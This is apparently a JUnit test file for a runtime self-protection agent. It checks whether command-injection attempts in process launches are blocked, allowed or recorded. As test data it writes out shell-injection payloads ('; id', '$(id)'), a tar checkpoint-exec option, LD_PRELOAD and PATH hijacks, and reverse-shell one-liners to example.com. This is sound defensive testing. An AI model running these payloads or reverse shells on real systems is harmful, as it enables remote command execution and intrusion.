package io.ohmyrasp.agent.core;

import static io.ohmyrasp.agent.core.Seen.loadLibrary;
import static io.ohmyrasp.agent.core.Seen.start;
import static io.ohmyrasp.agent.core.Seen.startScript;
import static io.ohmyrasp.agent.core.Seen.startWith;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertNull;

import java.util.List;
import org.junit.jupiter.api.Test;

/** What people send to a program that starts others. */
class StartTest {

  /** The program meant a word for its own command, and took two. A person who may hand in a script did not do it here. */
  @Test
  void whoeverBringsTheOptionBringsNoScript() {
    start("cmd", "/C", "id").sends("form name", "/C id").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    start("bash", "-c", "id").sends("form name", "-c id").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    start("bash", "-c", "id").sends("form script", "id").byUser().isRecorded(Choice.RUN_SCRIPT);
  }

  /** The command goes on in the request, before its name or behind it. A word that stands there alone is in many requests. */
  @Test
  void whoeverNamesTheProgramBringsItsArguments() {
    for (String sent : new String[] {"cat report.txt", "report.txt cat", "x=$(cat report.txt)"}) start("cat", "report.txt").sends("body", sent).isBlocked(Choice.START_PROGRAM);
    start("cat", "report.txt").sends("body", "my cat").byUser().isAllowed();
  }

  /** The program asks its machine for the letter of the disk. That does not say which file it is. */
  @Test
  void theLetterOfADiskIsNoProgram() {
    start("C:\\Windows\\System32\\cmd.exe", "/c", "dir").serving().writes("\\Windows\\System32\\cmd.exe", "/c", "dir").isAllowed();
  }

  /** The name of the program may be a piece of another word. Then nobody has said it. */
  @Test
  void aPieceOfALongerNameIsNotTheName() {
    start("curl").sends("query field", "url").isRecorded(Choice.START_PROGRAM);
    for (String sent : new String[] {"id.txt", "file-id", "/id", "a/id"}) start("id").sends("query file", sent).isRecorded(Choice.START_PROGRAM);
    for (String sent : new String[] {"id", "x id", "(id)"}) start("id").sends("query file", sent).isBlocked(Choice.START_PROGRAM);
  }

  /** A shell takes away the backslash before a sign and the quotes around a name, and then the sign is a letter like any other. */
  @Test
  void whatIsQuotedForTheShellIsAValue() {
    for (String value : new String[] {"kim", "my\\;files", "\\*.txt", "'my file'", "\"my file\""}) {
      start("sh", "-c", "ls " + value).sends("query name", value).writes("sh", "-c", "ls ").isAllowed();
    }
    for (String quote : new String[] {"\"", "'"}) {
      String before = "echo " + quote + "hello ";
      String after = quote + " > a.txt";
      start("sh", "-c", before + "kim; other" + after).sends("query name", "kim; other").writes("sh", "-c", before, after).isAllowed();
      String leaving = "a" + quote + " b " + quote + "c";
      start("sh", "-c", before + leaving + after).sends("query name", leaving).writes("sh", "-c", before, after).isBlocked(Choice.COMMAND_GRAMMAR);
    }
    start("sh", "-c", "echo \"kim$(date)\"").sends("query name", "kim").writes("sh", "-c", "echo \"", "$(date)\"").isAllowed();
    for (String value : new String[] {"${HOME}", "`id`", "$(id)"}) {
      start("sh", "-c", "echo \"hello " + value + "\"").sends("query name", value).writes("sh", "-c", "echo \"hello ").isBlocked(Choice.COMMAND_GRAMMAR);
    }
    // Between single quotes a backslash is a letter, and the quote behind it ends the text.
    start("sh", "-c", "echo 'a\\'; id #'").sends("query name", "a\\'; id #").writes("sh", "-c", "echo '").isBlocked(Choice.COMMAND_GRAMMAR);
    start("sh", "-c", "echo \"a\\\"; id #\" > a.txt").sends("query name", "a\\\"; id #").writes("sh", "-c", "echo \"", "\" > a.txt").isAllowed();
    // The shell says that a quote is missing.
    start("sh", "-c", "echo \"5$").sends("query price", "5$").writes("sh", "-c", "echo \"").isAllowed();
  }

  /** The program puts a version in the middle of the path to its tool. */
  @Test
  void whoeverLeadsOutOfTheDirectoryChoosesTheProgram() {
    String path = "/srv/tools/../../tmp/up/run";
    start(path + ".sh", "-x").writes("/srv/tools/", "/run.sh", "-x").sends("query version", "../../tmp/up").isBlocked(Choice.START_PROGRAM);
    start("sh", "-c", path + ".sh -x").writes("sh", "-c", "/srv/tools/", "/run.sh -x").sends("query version", "../../tmp/up").isBlocked(Choice.START_PROGRAM);
    loadLibrary(path + ".so").writes("/srv/tools/", "/run.so").sends("query version", "../../tmp/up").isBlocked(Choice.LOAD_CODE);
    start("/srv/tools/7.1/run.sh", "-x").writes("/srv/tools/", "/run.sh", "-x").sends("query version", "7.1").isAllowed();
  }

  /** Whoever pastes a piece of a program has the signs of a shell in it, and Maven puts such a command together in a class that is no longer running. */
  @Test
  void signsWithoutAWordSayNothing() {
    for (String text : List.of("if (a && b) return x;", "\"'\\\"`\", a", "use '\\t' for that", "say \"true\" (or not)")) {
      start("sh", "-c", "cd '/tmp/shop' && 'java' -version; true").sends("form text", text).writes("sh", "-c").isAllowed();
      startWith("LD_LIBRARY_PATH=/tmp/lib", "java").sends("form text", text + " in /tmp").writes("java").isRecorded(Choice.COMMAND_GRAMMAR);
      start("/opt/tools/git", "pull").sends("form text", text + " in /opt/tools and elsewhere").writes("git", "pull").isRecorded(Choice.START_PROGRAM);
    }
    // A program that splits a list of hosts asks each of them.
    for (String host : List.of("$(id)", "`id`", ";id", "a|id", "a&id")) {
      start("sh", "-c", "ping -c 1 " + host).sends("query hosts", "10.0.0.1," + host).writes("sh", "-c", "ping -c 1 ").isBlocked(Choice.COMMAND_GRAMMAR);
    }
  }

  @Test
  void aNameBehindADollarIsNoProgram() {
    start("sh", "-c", "echo $HOME").sends("query name", "HOME").writes("sh", "-c", "echo $").isAllowed();
    start("cmd", "/c", "echo %HOME% > a.txt").sends("query name", "HOME").writes("cmd", "/c", "echo %", "% > a.txt").isAllowed();
  }

  /** Windows knows a backslash in a path, and nothing else is quoted by it. */
  @Test
  void theShellsOfWindowsReadACommandInTheirOwnWay() {
    start("cmd", "/c", "dir C:\\my files").sends("query name", "C:\\my files").writes("cmd", "/c", "dir ").isAllowed();
    start("cmd", "/c", "dir C:\\& whoami").sends("query name", "C:\\& whoami").writes("cmd", "/c", "dir ").isBlocked(Choice.COMMAND_GRAMMAR);
    start("cmd.exe", "/d", "/s", "/c", "whoami /all > a.txt").sends("form tool", "whoami /all").writes("/d", "/s", "/c", " > a.txt").isBlocked(Choice.START_PROGRAM);
    start("powershell", "-Command", "dir 'my files; old' -Name").sends("query name", "my files; old").writes("powershell", "-Command", "dir '", "' -Name").isAllowed();
    start("powershell", "-Command", "dir kim; whoami").sends("query name", "kim; whoami").writes("powershell", "-Command", "dir ").isBlocked(Choice.COMMAND_GRAMMAR);
  }

  @Test
  void anOptionThatRunsCodeDoesSoInAShellToo() {
    String option = "--checkpoint-action=exec=id";
    for (String sent : new String[] {option, " " + option}) {
      start("sh", "-c", "tar cf a.tar" + (sent.equals(option) ? " " : "") + sent).sends("query name", sent).writes("sh", "-c", "tar cf a.tar").isBlocked(Choice.COMMAND_GRAMMAR);
    }
    // The program has the option, and the client the name of the file.
    start("sh", "-c", "git diff --output=kim.txt").sends("query name", "kim.txt").writes("sh", "-c", "git diff --output=").isAllowed();
    start("bash", "-c", "-e", "ping 8.8.8.8; id").sends("query host", "8.8.8.8; id").writes("bash", "-c", "-e", "ping ").isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** Two commands begin alike when they come from the same place, and each names a file of its own. */
  @Test
  void whoeverNamesAnotherFileDidNotWriteTheOption() {
    String agent = "-javaagent:/srv/a.jar";
    start("java", agent).sends("query options", agent).writes("java").isBlocked(Choice.COMMAND_GRAMMAR);
    start("java", agent).sends("message", "-javaagent:/srv/b.jar").writes("java").holds("/srv/a.jar").isAllowed();
    start("sh", "-c", "java " + agent).sends("message", "-javaagent:/srv/b.jar").writes("sh", "-c", "java ", "/srv/a.jar").isAllowed();
  }

  /** It prints something or waits for more. */
  @Test
  void aCommandMayEndWithAnOption() {
    for (String[] argv : new String[][] {{"bash", "-c"}, {"bash", "-c", "-x"}, {"cmd", "/c"}, {"python3", "-c"}, {"env", "-i"}, {"env", "A=1"}, {"sh"}}) start(argv).isAllowed();
    assertNull(Start.scriptOf(List.of("sh")));
    assertNull(Start.scriptOf(List.of("bash", "--version")));
  }

  @Test
  void theFileOfAScriptIsKnownFromTheCommand() {
    for (String option : new String[] {"-x", "--norc"}) assertEquals("/srv/run.sh", Start.scriptOf(List.of("bash", option, "/srv/run.sh", "a")));
    assertEquals("\\tools\\run.bat", Start.scriptOf(List.of("\\tools\\run.bat")));
  }

  @Test
  void aValueInAProgramOfAnInterpreterStaysAValue() {
    start("python3", "-c", "show('kim'); run('id')").sends("query name", "kim'); run('id").writes("python3", "-c", "show('", "')").isBlocked(Choice.COMMAND_GRAMMAR);
    // Where Java does not start the program itself, an argument ends at a zero.
    start("git", "archive", "--prefix=x\0--exec=id").sends("query prefix", "\0--exec=id").writes("git", "archive", "--prefix=x").isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** The files of a script that a program writes hold lines of its own. */
  @Test
  void aScriptInAFileIsJudgedByItsLines() {
    startScript("cd /srv\nsize=20\nexit 0", "bash", "/tmp/run").sends("query filter", "page=1;size=20;name").writes("bash").isAllowed();
    startScript("cd /srv\ndate\nexit 0", "bash", "/tmp/run").sends("query script", "date").isBlocked(Choice.RUN_SCRIPT);
    // So much was sent that not all of it was kept. The program shares a word with this script, and that explains nothing.
    startScript("echo one", "bash", "/tmp/run").sends("query id", "7").isCut().writes("bash", "/tmp/run", "echo").isBlocked(Choice.RUN_SCRIPT);
  }

  /** What stands behind the steps up is only the end of a script that somebody sent whole. It is all that is left where a program has worked out where they lead. */
  @Test
  void aScriptMayGoUpADirectory() {
    for (String script : List.of("cd ../build && make", "ls ../bin | wc -l; echo $(date +%Y)", "cp a.txt ../b/ && echo 'done; it works'", "cd /srv/shop\ncp build/x.jar ../out/x.jar\necho done")) {
      start("bash", "-c", script).sends("form command", script).byUser().isRecorded(Choice.RUN_SCRIPT);
      startScript("#!/bin/sh -xe\n" + script, "sh", "-xe", "/tmp/jenkins123.sh").sends("form command", script).byUser().isRecorded(Choice.RUN_SCRIPT);
    }
    start("sh", "-c", "ls /srv/x;id").sends("query name", "../x;id").writes("sh", "-c", "ls ").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    start("sh", "-c", "ls ../x;id").sends("query name", "../x;id").writes("sh", "-c", "ls ").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** The program writes its script to a file first. */
  @Test
  void aScriptInAFileIsReadLikeAnyOther() {
    for (String sent : List.of("data; id", "data\nid")) {
      startScript("cd /tmp\ntar czf backup.tgz " + sent, "bash", "/tmp/run7").sends("query name", sent).writes("bash", "cd /tmp\ntar czf backup.tgz ").isBlocked(Choice.COMMAND_GRAMMAR);
    }
    startScript("cd /tmp\ntar czf backup.tgz data", "bash", "/tmp/run7").sends("query name", "data").writes("bash", "cd /tmp\ntar czf backup.tgz ").isAllowed();
    // The name of the file says what it is written in when it runs by itself.
    startScript("print('kim'); run('id')", "/srv/jobs/a.py").sends("query name", "kim'); run('id").writes("print('", "')").isBlocked(Choice.COMMAND_GRAMMAR);
    startScript("print('kim; id')", "/srv/jobs/a.py").sends("query name", "kim; id").writes("/srv/jobs/a.py", "print('", "')").isAllowed();
  }

  /** Many programs have a name of one letter. The program's own code names it, or the client does. */
  @Test
  void aProgramMayHaveANameOfOneLetter() {
    start("w").serving().writes("w").isAllowed();
    start("w").sends("query name", "w").isBlocked(Choice.START_PROGRAM);
  }

  /** In these variables a blank separates one option or library from the next. */
  @Test
  void theClientMayNotAddToAVariableThatRunsCode() {
    for (String[] each : new String[][] {{"JAVA_TOOL_OPTIONS=-Xmx1g ", "-javaagent:/tmp/a.jar"}, {"NODE_OPTIONS=--max-old-space-size=100 ", "--require /tmp/a.js"}, {"LD_PRELOAD=a.so ", "/tmp/a.so"}, {"GIT_SSH_COMMAND=ssh ", "; id"}}) {
      startWith(each[0] + each[1], "java").sends("query name", each[1]).writes("java", each[0], each[0].substring(each[0].indexOf('=') + 1)).isBlocked(Choice.COMMAND_GRAMMAR);
    }
  }

  /** A program looks for others in the places that this names, one after another. */
  @Test
  void theClientMayNotNameAPlaceForPrograms() {
    for (String path : new String[] {"/tmp/x:/usr/bin", "/usr/bin:/tmp/x", "/usr/bin:/tmp/x:/bin", "C:\\bin;/tmp/x"}) {
      startWith("PATH=" + path, "/bin/true").sends("query name", "/tmp/x").isBlocked(Choice.COMMAND_GRAMMAR);
    }
    startWith("PATH=/srv/shop/kim/bin:/usr/bin", "/bin/true").sends("query name", "kim/bin").writes("/bin/true", "PATH=/srv/shop/", ":/usr/bin").isAllowed();
    startWith("PATH=/usr/bin", "/bin/true").sends("query name", "PATH=").writes("/bin/true", "/usr/bin").isAllowed();
  }

  /** A shell that listens to another machine, by whatever protocol and in whatever order it is written. */
  @Test
  void aShellForAnotherMachineIsAnAttackWhoeverStartsIt() {
    for (String script : new String[] {
        "sh -i >& /dev/udp/example.com/53 0>&1", "exec 5<>/dev/tcp/example.com/9; cat <&5 | sh -i", "flush -interval 5; sh -i </dev/tcp/example.com/9"}) {
      start("bash", "-c", script).isBlocked(Choice.KNOWN_ATTACK);
    }
    start("bash", "-c", "flush -interval 5 >/dev/tcp/example.com/9").isAllowed();
    start("nslookup", "my-dnslog.cn").isAllowed();
  }
}
